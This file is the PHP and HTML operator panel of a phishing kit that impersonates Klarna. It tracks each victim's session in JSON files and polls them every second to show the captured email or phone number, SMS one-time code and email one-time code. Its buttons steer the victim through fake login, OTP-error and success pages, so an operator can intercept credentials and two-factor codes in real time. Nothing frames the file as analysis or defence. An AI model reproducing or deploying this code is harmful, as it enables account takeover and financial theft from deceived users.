<?php
@error_reporting(0);
@ini_set('display_errors', 0);
@session_start();

function get_client_ip() {
    if(!empty($_SERVER['HTTP_CLIENT_IP'])) {
        $ip = $_SERVER['HTTP_CLIENT_IP'];
    } elseif(!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
    } else {
        $ip = $_SERVER['REMOTE_ADDR'];
    }
    if($ip == '::1') $ip = '127.0.0.1';
    return $ip;
}

if(!isset($_GET['id_user']) OR empty($_GET['id_user'])){
    exit("INVALID REQUESTS. PLEASE ACCESS THIS PAGE FROM A VALID LINK");
}

$target = $_GET['id_user'];
$file_name = str_replace('.','-', $target);
$jsonFilePath = "../panel/storage/{$file_name}.json";

@mkdir("../panel/storage", 0777, true);
@mkdir("../panel/admin", 0777, true);

$adminFile = "../panel/admin/admin.json";
if (!file_exists($adminFile)) {
    @file_put_contents($adminFile, json_encode(array("login_status" => array(array("ip" => "127.0.0.1", "time" => date("H:i:s-m/d/Y"))))));
}

if (!file_exists($jsonFilePath)) {
    $initial_data = array(
        "userStatus" => "<span class='online'>Online</span>",
        "id_user" => rand(10000, 99999),
        "current_page" => "Page Index",
        "user_ip" => $target . " - ",
        "timestamp" => date("Y-m-d H:i:s"),
        "user_agent" => "DEVICE: Unknown",
        "token" => "",
        "data" => array("data_1" => "", "data_2" => "", "data_3" => "", "data_4" => ""),
        "redirect_user" => ""
    );
    @file_put_contents($jsonFilePath, json_encode($initial_data));
}

$user_data = @json_decode(@file_get_contents($jsonFilePath), true);
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="stylesheet" href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css">
    <link rel="stylesheet" href="css/panel.css">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.1.1/css/all.min.css"
        integrity="sha512-KfkfwYDsLkIlwQp6LFnl8zNdLGxu9YAA1QvwINks4PhcElQSvqcyVLLD9aMhXd13uQjoXtEKNosOWaZqXgel0g=="
        crossorigin="anonymous" referrerpolicy="no-referrer" />
    <script src="https://code.jquery.com/jquery-3.6.0.min.js"></script>
    <link rel="icon" href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 100 100'><text y='.9em' font-size='90'>🩷</text></svg>">
    <title>Klarna Control Panel - <?php echo $_GET['id_user'];?></title>
</head>
<body>
    <!-- Navigation -->
    <nav>
        <div class="content-nav">
            <h3><span class="klarna-brand">Klarna<span>.</span></span> Control Panel</h3>
            <div class="parent-buttons-setting" id="menu">
                <button id="updatePage" class="buttons-settings"> <i class="fa-solid fa-rotate-right"></i> Reload</button>
            </div>
            <button class="button-menu" id="buttonMenu"><i class="fa-solid fa-bars" id="buttonIcon"></i> Menu</button>
        </div>
    </nav>

    <!-- Control Buttons -->
    <div class="container-buttons-control-user">
        <div class="container">
            <?php
                if (isset($_SESSION['message_panel'])) {
                    echo "<div class='message-panel'>" . $_SESSION['message_panel'] . "</div>";
                    unset($_SESSION['message_panel']);
                }
            ?>
            
            <h3 class="titles"><i class="fa-solid fa-gamepad" style="margin-right: 10px;"></i> Control</h3>
            <form action="./check-action.php" method="post">
                <input type="hidden" name="step" value="panel">
                <input type="hidden" name="id_vip" value="<?php echo $_GET['id_user'];?>">
                
                <button type="submit" name="to" class="buttons-control-users button-valid" value="login">Login</button>
                <button type="submit" name="to" class="buttons-control-users button-error" value="login-error">Login Error</button>
                <button type="submit" name="to" class="buttons-control-users button-valid" value="otp">OTP SMS</button>
                <button type="submit" name="to" class="buttons-control-users button-error" value="otp-error">OTP Error</button>
                <button type="submit" name="to" class="buttons-control-users button-valid" value="otp-mail">OTP Mail</button>
                <button type="submit" name="to" class="buttons-control-users button-error" value="otp-mail-error">OTP Mail Error</button>
                <button type="submit" name="to" class="buttons-control-users button-success" value="success" style="background: linear-gradient(135deg, #4CAF50, #2E7D32);"><i class="fa-solid fa-check-circle"></i> Success</button>
            </form>

            <h3 class="titles"><i class="fa-solid fa-chart-column" style="margin-right: 10px;"></i> Live Status</h3>
            <table class="table table-dark">
                <thead>
                    <tr>
                        <th>Status</th>
                        <th>Current Page</th>
                        <th>User IP</th>
                        <th>Timestamp</th>
                    </tr>
                </thead>
                <tbody id="tableBody"></tbody>
            </table>

            <h3 class="titles"><i class="fa-solid fa-database" style="margin-right: 10px;"></i> User Data</h3>
            <textarea id="userDataTextarea" style="width:100%;min-height:220px;background:#1a1a1a;color:#fff;border:1px solid #444;padding:10px;border-radius:12px;" readonly></textarea>
        </div>
    </div>

    <!-- Scripts -->
    <script>
    function fetchAndUpdateContent() {
        $.ajax({
            url: "../panel/storage/<?php echo $file_name?>.json",
            type: "GET",
            dataType: "json",
            cache: false,
            success: function(a) {
                updateTable(a);
                updateTextarea(a);
            },
            error: function(a, t, e) {
                console.error("Error fetching data:", e);
            }
        });
        setTimeout(fetchAndUpdateContent, 1000);
    }

    function updateTable(a) {
        let t = $("#tableBody");
        t.empty();
        let e = $("<tr>"),
            r = $("<td>").html(a.userStatus),
            d = $("<td>").text(a.current_page),
            n = $("<td>").text(a.user_ip),
            o = $("<td>").text(a.timestamp);
        e.append(r, d, n, o);
        t.append(e);
    }
    
    function updateTextarea(a) {
        if (a && a.data) {
            let content = "";
            if (a.data.data_1) content += "Email/Phone: " + a.data.data_1 + "\n";
            if (a.data.data_2) content += "OTP SMS: " + a.data.data_2 + "\n";
            if (a.data.data_3) content += "OTP Mail: " + a.data.data_3 + "\n";
            if (a.data.data_4) content += "Extra: " + a.data.data_4 + "\n";
            $("#userDataTextarea").val(content || "No data yet...");
        }
    }
    
    fetchAndUpdateContent();
    
    const updatePage = $("#updatePage");
    updatePage.click(function() {
        location.reload();
    });
    
    const menu = document.getElementById("menu"),
        buttonMenu = document.getElementById("buttonMenu"),
        buttonIcon = document.getElementById("buttonIcon");
        
    buttonMenu.addEventListener("click", () => {
        menu.classList.toggle("show-menu");
        buttonIcon.className = menu.classList.contains("show-menu") 
            ? "fa-solid fa-circle-xmark" 
            : "fa-solid fa-bars";
    });
    </script>
</body>
</html>
